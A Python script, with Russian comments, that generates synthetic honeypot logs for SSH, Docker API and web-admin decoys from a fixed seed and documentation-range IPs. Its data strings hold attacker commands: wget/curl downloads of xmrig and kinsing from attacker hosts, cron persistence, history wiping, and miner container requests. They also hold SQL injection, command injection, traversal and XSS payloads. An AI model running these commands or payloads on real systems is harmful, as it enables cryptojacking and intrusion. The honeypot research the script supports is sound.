#!/usr/bin/env python3
"""
Генератор набора событий для Эксперимента 1
(фоновый трафик интернет-ботов на honeypot-стенде).

Набор синтетический: IP-адреса взяты из документационных диапазонов RFC 5737
(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24); в manifest.json сохранено
предупреждение о синтетическом наборе.
Окно — 72 часа (20–23 декабря 2026 UTC). Артефакты создаются в
experiments/synthetic_exp1/ и не смешиваются с логами стенда (logs/).

Запуск:
    python3 scripts/generate_synthetic_exp1.py
    python3 scripts/generate_synthetic_exp1.py --out-dir путь/к/каталогу

Детерминирован: при одном и том же SEED результат совпадает.
"""

import argparse
import hashlib
import json
import random
from collections import Counter
from datetime import datetime, timedelta, timezone
from pathlib import Path

SEED = 20261226
UTC = timezone.utc

# Окно наблюдения: 72 часа (20–23 декабря 2026 UTC).
WINDOW_START = datetime(2026, 12, 20, 0, 0, 0, tzinfo=UTC)
WINDOW_END = datetime(2026, 12, 23, 0, 0, 0, tzinfo=UTC)
LATEST_START = datetime(2026, 12, 22, 23, 40, 0, tzinfo=UTC)

# Публичный адрес стенда в логах (RFC 5737 TEST-NET-3).
TARGET_IP = "203.0.113.10"
# Внутренний адрес контейнера Cowrie в honeynet.
COWRIE_DST_IP = "172.20.0.2"
# Идентификаторы сенсора.
SENSOR = "b4e1c9a7f2d3"
SENSOR_UUID = "6f1d0d9e-8b3c-4a61-9d67-2f6e8a1c4b77"

# Подсети RFC 5737:
#   192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24
SSH_FAILED_IPS = [
    ("192.0.2.11", 11), ("192.0.2.24", 9), ("192.0.2.37", 8),
    ("192.0.2.58", 6), ("192.0.2.73", 5), ("192.0.2.89", 4),
    ("192.0.2.101", 3),
    ("198.51.100.14", 10), ("198.51.100.31", 8), ("198.51.100.42", 6),
    ("198.51.100.55", 5), ("198.51.100.68", 4), ("198.51.100.79", 3),
    ("198.51.100.91", 2),
    ("203.0.113.17", 9), ("203.0.113.29", 7), ("203.0.113.41", 5),
    ("203.0.113.56", 4), ("203.0.113.63", 4), ("203.0.113.77", 3),
    ("203.0.113.88", 3), ("203.0.113.99", 2),
]
SSH_FAILED_SESSIONS = 126
# Эти же IP встречаются в веб-логе (сканер/сканер+SQLi), что даёт реалистичные
# пересечения между приманками — один бот пробует несколько сервисов.
SUCCESS_SSH_IP_1 = "198.51.100.101"
SUCCESS_SSH_IP_2 = "203.0.113.163"

DOCKER_IP_COUNTS = [
    ("192.0.2.121", 11), ("192.0.2.134", 9), ("192.0.2.147", 8),
    ("198.51.100.61", 7), ("198.51.100.74", 6), ("198.51.100.87", 6),
    ("203.0.113.171", 5), ("203.0.113.184", 5), ("203.0.113.197", 4),
    ("192.0.2.34", 4), ("203.0.113.141", 3), ("203.0.113.208", 3),
]

WEB_IP_COUNTS = [
    ("192.0.2.21", 18, "scanner"),
    ("192.0.2.34", 15, "bruteforce"),
    ("192.0.2.47", 12, "sqli"),
    ("192.0.2.60", 10, "mixed"),
    ("198.51.100.101", 9, "scanner"),
    ("198.51.100.112", 8, "bruteforce"),
    ("198.51.100.123", 7, "sqli"),
    ("198.51.100.134", 6, "mixed"),
    ("203.0.113.141", 6, "scanner"),
    ("203.0.113.152", 5, "bruteforce"),
    ("203.0.113.163", 5, "sqli"),
    ("203.0.113.174", 4, "mixed"),
    ("192.0.2.75", 4, "scanner"),
    ("198.51.100.145", 3, "bruteforce"),
    ("203.0.113.185", 3, "sqli"),
    ("192.0.2.88", 2, "mixed"),
    ("198.51.100.156", 2, "scanner"),
    ("203.0.113.196", 2, "bruteforce"),
]

SSH_VERSIONS = [
    "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6",
    "SSH-2.0-OpenSSH_7.4",
    "SSH-2.0-OpenSSH_9.6",
    "SSH-2.0-libssh_0.9.6",
    "SSH-2.0-libssh2_1.10.0",
    "SSH-2.0-Go",
    "SSH-2.0-PuTTY_Release_0.78",
    "SSH-2.0-paramiko_3.4.0",
    "SSH-2.0-OpenSSH_8.4p1 Debian-5+deb11u1",
]

SSH_USERNAMES = [
    "root", "root", "root", "root", "root", "admin", "admin", "ubuntu",
    "user", "debian", "oracle", "postgres", "test", "guest", "pi",
    "support", "deploy", "ci", "git", "ftp", "minecraft", "sol",
    "ansible", "docker", "jenkins", "azureuser", "ubuntu", "admin",
]
SSH_PASSWORDS = [
    "123456", "password", "admin", "12345678", "1234", "qwerty",
    "letmein", "123456789", "1q2w3e4r", "changeme", "default",
    "raspberry", "minecraft", "oracle", "postgres", "azureuser",
    "deploy", "ci", "toor", "test", "12345", "P@ssw0rd", "root123",
    "admin123", "ubuntu", "abc123", "password1", "111111", "000000",
    "qwerty123", "iloveyou", "welcome", "passw0rd",
]
# Пары, которые в userdb.txt реально приняла бы Cowrie (для успешных входов).
VALID_CREDENTIALS = {("root", "root"), ("admin", "admin123")}


def iso_us(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def iso_sec(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def rand_between(rng: random.Random, start: datetime, end: datetime) -> datetime:
    delta = (end - start).total_seconds()
    return start + timedelta(seconds=rng.uniform(0, max(0.0, delta)))


def rand_port(rng: random.Random) -> int:
    return rng.randint(32768, 60999)


def sha256_text(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


# ---------------------------------------------------------------------------
# Cowrie
# ---------------------------------------------------------------------------

def random_failed_creds(rng: random.Random) -> tuple[str, str]:
    while True:
        user = rng.choice(SSH_USERNAMES)
        password = rng.choice(SSH_PASSWORDS)
        if (user, password) not in VALID_CREDENTIALS:
            return user, password


def cowrie_session(
    rng: random.Random,
    src_ip: str,
    start_dt: datetime,
    attempts: list[tuple[str, str]] | None = None,
    success_cred: tuple[str, str] | None = None,
    commands: list[tuple[str, tuple[str, str] | None]] | None = None,
) -> list[tuple[datetime, dict]]:
    """Собирает события одной SSH-сессии Cowrie."""
    session = f"{rng.getrandbits(48):012x}"
    src_port = rand_port(rng)
    version = rng.choice(SSH_VERSIONS)
    t = start_dt
    start = start_dt
    events: list[tuple[datetime, dict]] = []

    def base(eventid: str, event_time: datetime) -> dict:
        return {
            "session": session,
            "protocol": "ssh",
            "src_ip": src_ip,
            "src_port": src_port,
            "dst_ip": COWRIE_DST_IP,
            "dst_port": 2222,
            "eventid": eventid,
            "sensor": SENSOR,
            "uuid": SENSOR_UUID,
            "timestamp": iso_us(event_time),
        }

    e = base("cowrie.session.connect", t)
    e["message"] = (
        f"New connection: {src_ip}:{src_port} "
        f"({COWRIE_DST_IP}:2222) [session: {session}]"
    )
    events.append((t, e))

    t += timedelta(milliseconds=rng.randint(1, 40))
    e = base("cowrie.client.version", t)
    e["version"] = version
    e["message"] = f"Remote SSH version: {version}"
    events.append((t, e))

    t += timedelta(milliseconds=rng.randint(50, 350))

    if attempts is not None:
        for user, password in attempts:
            t += timedelta(seconds=rng.uniform(0.08, 1.6))
            e = base("cowrie.login.failed", t)
            e["username"] = user
            e["password"] = password
            e["message"] = f"login attempt [{user}/{password}] failed"
            events.append((t, e))

        duration_ms = max(1, int((t - start).total_seconds() * 1000) + rng.randint(80, 600))
        t += timedelta(milliseconds=duration_ms - int((t - start).total_seconds() * 1000))
        e = base("cowrie.session.closed", t)
        e["duration_ms"] = duration_ms
        e["message"] = f"Connection lost after {duration_ms} milliseconds"
        events.append((t, e))
        return events

    # Успешный вход по слабому паролю (фоновый сценарий).
    user, password = success_cred or ("root", "root")
    t += timedelta(milliseconds=rng.randint(100, 600))
    e = base("cowrie.login.success", t)
    e["username"] = user
    e["password"] = password
    e["message"] = f"login attempt [{user}/{password}] succeeded"
    events.append((t, e))

    t += timedelta(milliseconds=rng.randint(100, 400))
    e = base("cowrie.client.size", t)
    e["width"] = 120
    e["height"] = 36
    e["message"] = "Terminal Size: 120 36"
    events.append((t, e))

    t += timedelta(milliseconds=rng.randint(20, 200))
    e = base("cowrie.session.params", t)
    e["arch"] = "linux-x64-lsb"
    e["message"] = ""
    events.append((t, e))

    for cmd, download in commands or []:
        t += timedelta(seconds=rng.uniform(0.25, 1.8))
        e = base("cowrie.command.input", t)
        e["input"] = cmd
        e["message"] = f"CMD: {cmd}"
        events.append((t, e))

        if download:
            url, marker = download
            t += timedelta(milliseconds=rng.randint(50, 350))
            outfile_hash = sha256_text(marker)
            e = base("cowrie.session.file_download", t)
            e["url"] = url
            e["outfile"] = f"var/lib/cowrie/downloads/{outfile_hash}"
            e["shasum"] = outfile_hash
            e["duplicate"] = False
            e["message"] = f"Downloaded file {outfile_hash} from {url}"
            events.append((t, e))

    duration_ms = max(1, int((t - start).total_seconds() * 1000) + rng.randint(100, 700))
    close_t = start + timedelta(milliseconds=duration_ms)
    tty_hash = sha256_text(f"tty-{session}")
    e = base("cowrie.log.closed", close_t)
    e["ttylog"] = f"var/lib/cowrie/tty/{tty_hash}"
    e["size"] = rng.randint(3500, 5200)
    e["shasum"] = tty_hash
    e["duplicate"] = False
    e["duration_ms"] = duration_ms
    e["message"] = f"Closing TTY Log: var/lib/cowrie/tty/{tty_hash} after {duration_ms} milliseconds"
    events.append((close_t, e))

    closed_t = close_t + timedelta(milliseconds=rng.randint(50, 300))
    e = base("cowrie.session.closed", closed_t)
    e["duration_ms"] = int((closed_t - start).total_seconds() * 1000)
    e["message"] = f"Connection lost after {e['duration_ms']} milliseconds"
    events.append((closed_t, e))
    return events


def generate_cowrie(rng: random.Random) -> list[tuple[datetime, dict]]:
    events: list[tuple[datetime, dict]] = []

    # 1. Провальные сессии SSH-брутфорса: 126 сессий с разной интенсивностью.
    ip_weights = [w for _, w in SSH_FAILED_IPS]
    ip_names = [ip for ip, _ in SSH_FAILED_IPS]
    chosen_ips = rng.choices(ip_names, weights=ip_weights, k=SSH_FAILED_SESSIONS)
    per_ip = Counter(chosen_ips)

    for ip, count in per_ip.items():
        # Кластер сессий одного бота (от 45 до 300 секунд между сессиями).
        max_span = timedelta(seconds=count * 300 + 60)
        latest_base = LATEST_START - max_span
        base = rand_between(rng, WINDOW_START, latest_base)
        for _ in range(count):
            n_attempts = rng.choice([1, 2, 2, 3, 3, 4, 4, 5, 6, 8, 10])
            attempts = [random_failed_creds(rng) for _ in range(n_attempts)]
            start = base + timedelta(seconds=rng.uniform(0, 30))
            events.extend(cowrie_session(rng, ip, start, attempts=attempts))
            base += timedelta(seconds=rng.uniform(45, 300))

    # 2. Два успешных входа по слабым паролям из userdb.txt
    #    (root:root и admin:admin123) с попытками закрепления и майнером.
    success_specs = [
        (
            SUCCESS_SSH_IP_1, ("root", "root"),
            [
                ("whoami", None),
                ("uname -a", None),
                ("cat /proc/cpuinfo", None),
                ("wget http://198.51.100.101/xmrig -O /tmp/xmrig",
                 ("http://198.51.100.101/xmrig", "xmrig-sample")),
                ("chmod +x /tmp/xmrig", None),
                ("/tmp/xmrig -o stratum+tcp://198.51.100.101:3333 -u ci-worker-04 -p x", None),
                ("echo '* * * * * /tmp/xmrig' | crontab -", None),
                ("history -c", None),
                ("exit", None),
            ],
        ),
        (
            SUCCESS_SSH_IP_2, ("admin", "admin123"),
            [
                ("whoami", None),
                ("cat /etc/passwd", None),
                ("uname -a", None),
                ("curl http://203.0.113.163/kinsing -o /tmp/kinsing",
                 ("http://203.0.113.163/kinsing", "kinsing-sample")),
                ("chmod 777 /tmp/kinsing", None),
                ("/tmp/kinsing", None),
                ("rm -rf /tmp/*", None),
                ("exit", None),
            ],
        ),
    ]
    for ip, cred, commands in success_specs:
        start = rand_between(rng, WINDOW_START, LATEST_START)
        events.extend(cowrie_session(rng, ip, start, success_cred=cred, commands=commands))

    events.sort(key=lambda item: item[0])
    return events


# ---------------------------------------------------------------------------
# Fake Docker API
# ---------------------------------------------------------------------------

DOCKER_UAS = [
    "curl/7.81.0",
    "python-requests/2.31.0",
    "Go-http-client/1.1",
    "masscan/1.3",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "zgrab/0.x",
    "Wget/1.21.3",
]

DOCKER_IMAGES = [
    ("alpine:latest", ["sh", "-c", "echo hello; sleep 5"]),
    ("ubuntu:22.04", ["sh", "-c", "echo healthcheck"]),
    ("xmrig/xmrig:latest", ["xmrig", "-o", "stratum+tcp://198.51.100.101:3333", "-u", "worker-ci04"]),
    ("busybox:latest", ["sh", "-c", "id; uname -a"]),
    ("kinsing:latest", ["/tmp/kinsing"]),
]


def docker_request(
    rng: random.Random,
    src_ip: str,
    dt: datetime,
    spec: tuple,
) -> dict:
    """Создаёт одну запись в формате logs/dockerapi/dockerapi.jsonl."""
    method, raw_path, api_path, action = spec[:4]
    extra = spec[4] if len(spec) > 4 else {}
    body = extra.get("body", "")
    headers = {
        "Accept-Encoding": "identity",
        "Host": f"{TARGET_IP}:2375",
        "User-Agent": rng.choice(DOCKER_UAS),
        "Connection": "close",
    }
    if method == "POST":
        headers["Content-Length"] = str(len(body.encode("utf-8")))
        if body:
            headers["Content-Type"] = "application/json"
    event = {
        "src_ip": src_ip,
        "method": method,
        "path": raw_path,
        "headers": headers,
        "body": body,
        "api_path": api_path,
        "action": action,
    }
    event.update(extra.get("fields", {}))
    event["ts"] = dt.timestamp()
    event["ts_iso"] = iso_sec(dt)
    return event


def docker_specs(container_name: str, cid: str) -> dict[str, list[tuple]]:
    def post_create(name: str, image: str, cmd: list[str], env: list[str]) -> tuple:
        body = json.dumps({
            "Image": image,
            "Cmd": cmd,
            "Env": env,
            "HostConfig": {"AutoRemove": True, "NetworkMode": "bridge"},
        })
        return (
            "POST", f"/containers/create?name={name}", "/containers/create",
            "create_container_attempt",
            {
                "body": body,
                "fields": {
                    "container_name": name,
                    "requested_image": image,
                    "requested_cmd": cmd,
                    "requested_env": env,
                    "host_config": {"AutoRemove": True, "NetworkMode": "bridge"},
                },
            },
        )

    scanner = [
        ("GET", "/_ping", "/_ping", "ping_probe"),
        ("GET", "/v1.43/version", "/version", "version_probe"),
        ("GET", "/info", "/info", "info_probe"),
        ("GET", "/containers/json?all=1", "/containers/json", "list_containers"),
        ("GET", "/images/json", "/images/json", "list_images"),
    ]

    def exploit_profile() -> list[tuple]:
        image = "xmrig/xmrig:latest"
        worker_id = container_name
        cmd = ["xmrig", "-o", "stratum+tcp://198.51.100.101:3333", "-u", worker_id]
        exec_cmd = ["sh", "-c", "id; uname -a; ls -la /tmp"]
        exec_body = json.dumps({
            "AttachStdin": False, "AttachStdout": True, "AttachStderr": True,
            "Tty": False, "Cmd": exec_cmd,
        })
        return [
            ("GET", "/v1.43/version", "/version", "version_probe"),
            post_create(container_name, image, cmd, [f"WORKER_ID={worker_id}"]),
            ("POST", f"/v1.43/containers/{cid}/start", f"/containers/{cid}/start", "start_container_attempt"),
            ("GET", f"/containers/{cid}/json", f"/containers/{cid}/json", "inspect_container"),
            ("POST", "/v1.43/images/create?fromImage=xmrig&tag=latest", "/images/create", "image_pull_attempt",
             {"fields": {"requested_image": "xmrig:latest"}}),
            ("POST", f"/v1.43/containers/{cid}/exec", f"/containers/{cid}/exec", "exec_attempt",
             {"body": exec_body, "fields": {
                 "requested_cmd": exec_cmd,
                 "exec_attach_stdin": False, "exec_tty": False,
             }}),
            ("POST", "/v1.43/build?t=local/app:latest", "/build", "unknown_post", {"body": "{}"}),
            ("GET", "/v1.43/secrets", "/secrets", "unknown_get"),
        ]

    return {"scanner": scanner, "exploit": exploit_profile()}


def generate_docker(rng: random.Random) -> list[tuple[datetime, dict]]:
    events: list[tuple[datetime, dict]] = []

    for idx, (ip, count) in enumerate(DOCKER_IP_COUNTS):
        profile_name = "exploit" if idx % 2 == 0 else "scanner"
        cid = f"{rng.getrandbits(48):012x}"
        container_name = f"worker-{rng.randint(0x1000, 0xffff):04x}"
        profile = docker_specs(container_name, cid)[profile_name]
        max_span = timedelta(seconds=count * 120 + 60)
        base = rand_between(rng, WINDOW_START, LATEST_START - max_span)
        for i in range(count):
            spec = profile[i % len(profile)]
            dt = base + timedelta(seconds=i * rng.uniform(15, 120) + rng.uniform(0, 5))
            events.append((dt, docker_request(rng, ip, dt, spec)))
    events.sort(key=lambda item: item[0])
    return events


# ---------------------------------------------------------------------------
# Fake Web Admin
# ---------------------------------------------------------------------------

WEB_UAS = {
    "scanner": [
        "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
        "masscan/1.3",
        "zgrab/0.x",
        "Go-http-client/1.1",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    ],
    "bruteforce": [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "python-requests/2.31.0",
        "curl/7.81.0",
    ],
    "sqli": [
        "sqlmap/1.7.2#stable",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "python-requests/2.31.0",
    ],
    "mixed": [
        "python-requests/2.31.0",
        "curl/7.81.0",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Go-http-client/1.1",
    ],
}

SCANNER_PATHS = [
    "/.env", "/.git/config", "/wp-admin/", "/phpmyadmin/index.php",
    "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    "/actuator/env", "/actuator/heapdump", "/solr/admin/info/system",
    "/console/login/LoginForm.jsp", "/manager/html", "/jenkins/script",
    "/cgi-bin/luci/", "/boaform/admin/formLogin", "/HNAP1/",
    "/setup.cgi", "/goform/setup",
    "/device.rsp?opt=sys&cmd=___SYS_INFO___",
    "/gponform/diag_Form?images/", "/backup.zip", "/.aws/credentials",
    "/id_rsa", "/server-status", "/owa/auth/logon.aspx",
    "/autodiscover/autodiscover.xml", "/geoserver/web/",
    "/struts2-showcase/", "/remote/login", "/global-protect/login.esp",
    "/v2/_catalog", "/swagger-ui.html", "/api-docs", "/config.json",
    "/backup.sql", "/etc/passwd", "/proc/self/environ",
]
LOGIN_VIEW_PATHS = [
    "/", "/admin", "/login", "/admin/login", "/api/login",
    "/api/auth/login", "/auth/login", "/user/login", "/wp-login.php",
]
STATUS_PATHS = ["/status", "/api/status", "/health", "/healthz"]
WEB_LOGIN_USERS = ["admin", "root", "administrator", "user", "test", "ubuntu"]
WEB_LOGIN_PASSWORDS = [
    "admin", "admin123", "password", "123456", "root", "toor", "password1",
    "qwerty", "letmein", "P@ssw0rd", "changeme", "test123",
]
SQLI_BODIES = [
    "username=admin' OR 1=1--&password=x",
    "username=admin' UNION SELECT NULL,NULL--&password=x",
    "username=admin' OR '1'='1&password=admin' OR '1'='1",
    "username=admin'--&password=x",
    "username=admin' AND 1=2 UNION ALL SELECT 1,2,3--&password=x",
]
TRAVERSAL_BODIES = [
    "username=../../etc/passwd&password=x",
    "username=..%2F..%2Fetc%2Fpasswd&password=x",
]
CMDINJ_BODIES = [
    "username=admin;id&password=x",
    "username=$(id)&password=x",
    "username=admin|whoami&password=x",
]
XSS_BODIES = [
    "username=<script>alert(1)</script>&password=x",
    "username=<svg onload=alert(1)>&password=x",
]
UNKNOWN_POSTS = [
    ("/api/upload", "application/json", '{"file":"report.txt","content":"test"}'),
    ("/admin/backup", "application/x-www-form-urlencoded", "action=create&name=prod"),
    ("/api/v1/import", "application/json", '{"source":"backup"}'),
    ("/api/config", "application/x-www-form-urlencoded", "debug=true"),
]
UNKNOWN_GETS = ["/admin/config", "/debug/vars", "/api/v1/users", "/api/v1/settings"]


def web_login_view(rng: random.Random, path: str, ua_pool: list[str], dt: datetime, ip: str) -> tuple[datetime, dict]:
    return dt, web_event(rng, ip, dt, "GET", path, "view_login_page", "", rng.choice(ua_pool))


def web_event(
    rng: random.Random, src_ip: str, dt: datetime, method: str, path: str,
    action: str, body: str, user_agent: str,
) -> dict:
    headers = {
        "Host": f"{TARGET_IP}:8080",
        "User-Agent": user_agent,
        "Accept": "*/*",
        "Connection": "close",
    }
    if method == "POST":
        headers["Content-Type"] = (
            "application/json" if body.strip().startswith("{") else "application/x-www-form-urlencoded"
        )
        headers["Content-Length"] = str(len(body.encode("utf-8")))
    return {
        "src_ip": src_ip,
        "method": method,
        "path": path,
        "user_agent": user_agent,
        "headers": headers,
        "body": body,
        "action": action,
        "ts": dt.timestamp(),
        "ts_iso": iso_sec(dt),
    }


def make_web_spec(rng: random.Random, profile: str) -> dict:
    """Возвращает описание одного HTTP-запроса для выбранного профиля бота."""
    if profile == "scanner":
        kind = rng.choices(
            ["scanner", "login_view", "status", "unknown_get"],
            weights=[70, 15, 8, 7], k=1,
        )[0]
    elif profile == "bruteforce":
        kind = rng.choices(
            ["plain_login", "login_view", "scanner", "status"],
            weights=[65, 25, 5, 5], k=1,
        )[0]
    elif profile == "sqli":
        kind = rng.choices(
            ["sqli_login", "traversal_login", "cmd_login", "xss_login", "login_view", "unknown_post"],
            weights=[40, 15, 12, 10, 15, 8], k=1,
        )[0]
    else:
        kind = rng.choices(
            ["scanner", "login_view", "plain_login", "sqli_login", "status", "unknown_get", "unknown_post"],
            weights=[30, 20, 20, 10, 8, 7, 5], k=1,
        )[0]

    ua_pool_key = profile if profile in WEB_UAS else "mixed"
    ua = rng.choice(WEB_UAS[ua_pool_key])

    if kind == "scanner":
        return {"method": "GET", "path": rng.choice(SCANNER_PATHS), "action": "known_scanner_path",
                "body": "", "ua": rng.choice(WEB_UAS["scanner"])}
    if kind == "login_view":
        return {"method": "GET", "path": rng.choice(LOGIN_VIEW_PATHS), "action": "view_login_page",
                "body": "", "ua": ua}
    if kind == "status":
        return {"method": "GET", "path": rng.choice(STATUS_PATHS), "action": "status_probe",
                "body": "", "ua": ua}
    if kind == "plain_login":
        user = rng.choice(WEB_LOGIN_USERS)
        password = rng.choice(WEB_LOGIN_PASSWORDS)
        return {"method": "POST", "path": rng.choice(["/login", "/wp-login.php", "/admin/login"]),
                "action": "login_attempt", "body": f"username={user}&password={password}",
                "ua": rng.choice(WEB_UAS["bruteforce"])}
    if kind == "sqli_login":
        return {"method": "POST", "path": "/login", "action": "login_attempt",
                "body": rng.choice(SQLI_BODIES), "ua": "sqlmap/1.7.2#stable"}
    if kind == "traversal_login":
        return {"method": "POST", "path": "/login", "action": "login_attempt",
                "body": rng.choice(TRAVERSAL_BODIES), "ua": ua}
    if kind == "cmd_login":
        return {"method": "POST", "path": "/login", "action": "login_attempt",
                "body": rng.choice(CMDINJ_BODIES), "ua": ua}
    if kind == "xss_login":
        return {"method": "POST", "path": "/login", "action": "login_attempt",
                "body": rng.choice(XSS_BODIES), "ua": ua}
    if kind == "unknown_post":
        path, _ctype, body = rng.choice(UNKNOWN_POSTS)
        return {"method": "POST", "path": path, "action": "unknown_post", "body": body, "ua": ua}
    return {"method": "GET", "path": rng.choice(UNKNOWN_GETS), "action": "unknown_get",
            "body": "", "ua": ua}


def generate_web(rng: random.Random) -> list[tuple[datetime, dict]]:
    events: list[tuple[datetime, dict]] = []
    for ip, count, profile in WEB_IP_COUNTS:
        max_span = timedelta(seconds=count * 150 + 60)
        base = rand_between(rng, WINDOW_START, LATEST_START - max_span)
        for i in range(count):
            spec = make_web_spec(rng, profile)
            dt = base + timedelta(seconds=i * rng.uniform(5, 150) + rng.uniform(0, 5))
            events.append((dt, web_event(rng, ip, dt, spec["method"], spec["path"],
                                         spec["action"], spec["body"], spec["ua"])))
    events.sort(key=lambda item: item[0])
    return events


# ---------------------------------------------------------------------------
# Запись
# ---------------------------------------------------------------------------

def write_jsonl(path: Path, records: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8", newline="\n") as f:
        for rec in records:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")


def main() -> None:
    parser = argparse.ArgumentParser(description="Генератор набора Эксперимента 1")
    parser.add_argument(
        "--out-dir",
        default=str(Path(__file__).resolve().parent.parent / "experiments" / "synthetic_exp1"),
        help="каталог для сгенерированных логов (по умолчанию experiments/synthetic_exp1)",
    )
    args = parser.parse_args()
    out_dir = Path(args.out_dir)
    rng = random.Random(SEED)

    cowrie_events = generate_cowrie(rng)
    docker_events = generate_docker(rng)
    web_events = generate_web(rng)

    base = out_dir / "logs"
    write_jsonl(base / "cowrie" / "cowrie.json", [ev for _, ev in cowrie_events])
    write_jsonl(base / "dockerapi" / "dockerapi.jsonl", [ev for _, ev in docker_events])
    write_jsonl(base / "webadmin" / "webadmin.jsonl", [ev for _, ev in web_events])

    manifest = {
        "seed": SEED,
        "generator": "scripts/generate_synthetic_exp1.py",
        "warning": (
            "SYNTHETIC DATA ONLY. Not real internet traffic. "
            "IPs use RFC 5737 documentation ranges."
        ),
        "window_start_utc": iso_sec(WINDOW_START),
        "window_end_utc": iso_sec(WINDOW_END),
        "counts": {
            "cowrie_records": len(cowrie_events),
            "dockerapi_records": len(docker_events),
            "webadmin_records": len(web_events),
        },
        "unique_src_ips": {
            "cowrie": len({ev["src_ip"] for _, ev in cowrie_events}),
            "dockerapi": len({ev["src_ip"] for _, ev in docker_events}),
            "webadmin": len({ev["src_ip"] for _, ev in web_events}),
        },
    }
    (out_dir / "manifest.json").write_text(
        json.dumps(manifest, ensure_ascii=False, indent=2) + "\n", encoding="utf-8"
    )

    print(f"[+] Набор записан в {out_dir}")
    print(f"    Cowrie:   {len(cowrie_events)} записей, {manifest['unique_src_ips']['cowrie']} IP")
    print(f"    Docker:   {len(docker_events)} записей, {manifest['unique_src_ips']['dockerapi']} IP")
    print(f"    Web:      {len(web_events)} записей, {manifest['unique_src_ips']['webadmin']} IP")


if __name__ == "__main__":
    main()
